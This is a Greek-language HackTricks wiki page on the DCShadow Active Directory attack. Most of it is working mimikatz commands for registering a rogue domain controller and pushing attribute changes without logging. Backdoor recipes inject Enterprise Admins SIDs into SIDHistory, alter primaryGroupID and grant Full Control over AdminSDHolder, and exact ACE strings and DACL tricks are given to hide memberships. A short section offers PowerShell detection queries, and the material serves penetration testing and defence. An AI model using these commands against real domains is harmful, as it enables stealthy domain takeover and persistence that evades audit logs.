# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Βασικές πληροφορίες

Καταχωρίζει έναν **νέο ελεγκτή τομέα** στο AD και τον χρησιμοποιεί για να **προωθεί χαρακτηριστικά** (SIDHistory, SPN...) σε καθορισμένα αντικείμενα **χωρίς** να αφήνει **αρχεία καταγραφής** σχετικά με τις **τροποποιήσεις**. Χρειάζεστε δικαιώματα **DA** και πρέπει να βρίσκεστε μέσα στον **ριζικό τομέα**.\
Λάβετε υπόψη ότι αν χρησιμοποιήσετε λανθασμένα δεδομένα, θα εμφανιστούν αρκετά άσχημα αρχεία καταγραφής.<sup>[[2]](#references)</sup>

Για να εκτελέσετε την επίθεση, χρειάζεστε 2 στιγμιότυπα του mimikatz. Το ένα θα εκκινήσει τους διακομιστές RPC με δικαιώματα SYSTEM (εδώ πρέπει να καθορίσετε τις αλλαγές που θέλετε να πραγματοποιήσετε) και το άλλο στιγμιότυπο θα χρησιμοποιηθεί για την αποστολή των τιμών:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Σημειώστε ότι το **`elevate::token`** δεν θα λειτουργήσει στη συνεδρία `mimikatz1`, καθώς αυτό ανύψωσε τα δικαιώματα του νήματος, ενώ εμείς πρέπει να ανυψώσουμε το **δικαίωμα της διεργασίας**.\
Μπορείτε επίσης να επιλέξετε ένα αντικείμενο «LDAP»: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Μπορείτε να προωθήσετε τις αλλαγές ως DA ή ως χρήστης με αυτά τα ελάχιστα δικαιώματα:

- Στο **αντικείμενο τομέα**:
  - _DS-Install-Replica_ (Προσθήκη/αφαίρεση ρεπλίκας στον τομέα)
  - _DS-Replication-Manage-Topology_ (Διαχείριση τοπολογίας αναπαραγωγής)
  - _DS-Replication-Synchronize_ (Συγχρονισμός αναπαραγωγής)
- Στο **αντικείμενο Sites** (και τα θυγατρικά του) μέσα στο **κοντέινερ Configuration**:
  - _CreateChild και DeleteChild_
- Στο αντικείμενο του **υπολογιστή που είναι καταχωρισμένος ως DC**:
  - _WriteProperty_ (όχι Write)
- Στο **αντικείμενο-στόχο**:
  - _WriteProperty_ (όχι Write)

Μπορείτε να χρησιμοποιήσετε το [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) για να εκχωρήσετε αυτά τα δικαιώματα σε έναν χρήστη χωρίς προνόμια (σημειώστε ότι αυτό θα αφήσει ορισμένα αρχεία καταγραφής). Αυτό είναι πολύ πιο περιοριστικό από το να έχετε δικαιώματα DA.\
Για παράδειγμα: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Αυτό σημαίνει ότι το όνομα χρήστη _**student1**_ , όταν συνδέεται στον υπολογιστή _**mcorp-student1**_ , έχει δικαιώματα DCShadow στο αντικείμενο _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Χρήση του DCShadow για τη δημιουργία κερκόπορτων

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Κατάχρηση της κύριας ομάδας, κενά στην απαρίθμηση και ανίχνευση

- Το `primaryGroupID` είναι ξεχωριστό χαρακτηριστικό από τη λίστα `member` της ομάδας. Το DCShadow/DSInternals μπορεί να το εγγράψει απευθείας (π.χ. να ορίσει `primaryGroupID=512` για τους **Domain Admins**) χωρίς επιβολή από το LSASS του συστήματος, αλλά το AD εξακολουθεί να **μετακινεί** τον χρήστη: η αλλαγή του PGID αφαιρεί πάντα τη συμμετοχή από την προηγούμενη κύρια ομάδα (η ίδια συμπεριφορά ισχύει για οποιαδήποτε ομάδα-στόχο), επομένως δεν μπορείτε να διατηρήσετε τη συμμετοχή στην παλιά κύρια ομάδα.<sup>[[1]](#references)</sup>
- Τα προεπιλεγμένα εργαλεία δεν επιτρέπουν την αφαίρεση ενός χρήστη από την τρέχουσα κύρια ομάδα του (`ADUC`, `Remove-ADGroupMember`), επομένως η αλλαγή του PGID συνήθως απαιτεί απευθείας εγγραφές στον κατάλογο (DCShadow/`Set-ADDBPrimaryGroup`).
- Η αναφορά συμμετοχών είναι ασυνεπής:
  - **Περιλαμβάνουν** μέλη που προκύπτουν από την κύρια ομάδα: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Κέντρο διαχείρισης.
  - **Παραλείπουν** μέλη που προκύπτουν από την κύρια ομάδα: `Get-ADGroup "Domain Admins" -Properties member`, το ADSI Edit κατά την επιθεώρηση του `member`, `Get-ADUser <user> -Properties memberOf`.
- Οι αναδρομικοί έλεγχοι μπορεί να παραλείψουν μέλη της κύριας ομάδας, αν η **ίδια η κύρια ομάδα είναι ένθετη** (π.χ. το PGID του χρήστη δείχνει σε μια ένθετη ομάδα μέσα στους Domain Admins)· τα `Get-ADGroupMember -Recursive` ή τα αναδρομικά φίλτρα LDAP δεν θα επιστρέψουν αυτόν τον χρήστη, εκτός αν η αναδρομή επιλύει ρητά τις κύριες ομάδες.
- Τεχνάσματα DACL: οι εισβολείς μπορούν να **αρνηθούν το ReadProperty** στο `primaryGroupID` του χρήστη (ή στο χαρακτηριστικό `member` της ομάδας για ομάδες που δεν προστατεύονται από το AdminSDHolder), αποκρύπτοντας την πραγματική συμμετοχή από τα περισσότερα ερωτήματα PowerShell· το `net group` θα εξακολουθήσει να επιλύει τη συμμετοχή. Οι ομάδες που προστατεύονται από το AdminSDHolder θα επαναφέρουν αυτές τις αρνήσεις.

Παραδείγματα εντοπισμού/παρακολούθησης:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Επαληθεύστε τις προνομιούχες ομάδες συγκρίνοντας την έξοδο του `Get-ADGroupMember` με την έξοδο του `Get-ADGroup -Properties member` ή του ADSI Edit, για να εντοπίσετε αποκλίσεις που οφείλονται στο `primaryGroupID` ή σε κρυφά χαρακτηριστικά.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - Εκχώρηση δικαιωμάτων DCShadow μέσω του DCShadow (χωρίς τροποποιημένα αρχεία καταγραφής δικαιωμάτων)

Πρέπει να προσθέσουμε τα ακόλουθα ACE με το SID του χρήστη μας στο τέλος:<sup>[[2]](#references)</sup>

- Στο αντικείμενο του τομέα:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Στο αντικείμενο του υπολογιστή του εισβολέα: `(A;;WP;;;UserSID)`
- Στο αντικείμενο του χρήστη-στόχου: `(A;;WP;;;UserSID)`
- Στο αντικείμενο Sites του κοντέινερ Configuration: `(A;CI;CCDC;;;UserSID)`

Για να λάβετε το τρέχον ACE ενός αντικειμένου: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

Σε αυτήν την περίπτωση πρέπει να κάνετε **αρκετές αλλαγές**, όχι μόνο μία. Στη **συνεδρία mimikatz1** (διακομιστής RPC), χρησιμοποιήστε την παράμετρο **`/stack` με κάθε αλλαγή**. Στη συνέχεια, πρέπει να χρησιμοποιήσετε το **`/push`** μόνο μία φορά, για να εφαρμοστούν όλες οι αλλαγές που έχουν τοποθετηθεί στη στοίβα από τον κακόβουλο διακομιστή.

[**Περισσότερες πληροφορίες για το DCShadow στο ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [TrustedSec - Περιπέτειες με τη συμπεριφορά, την αναφορά και την εκμετάλλευση της κύριας ομάδας](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Ανάλυση του DCShadow στο ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
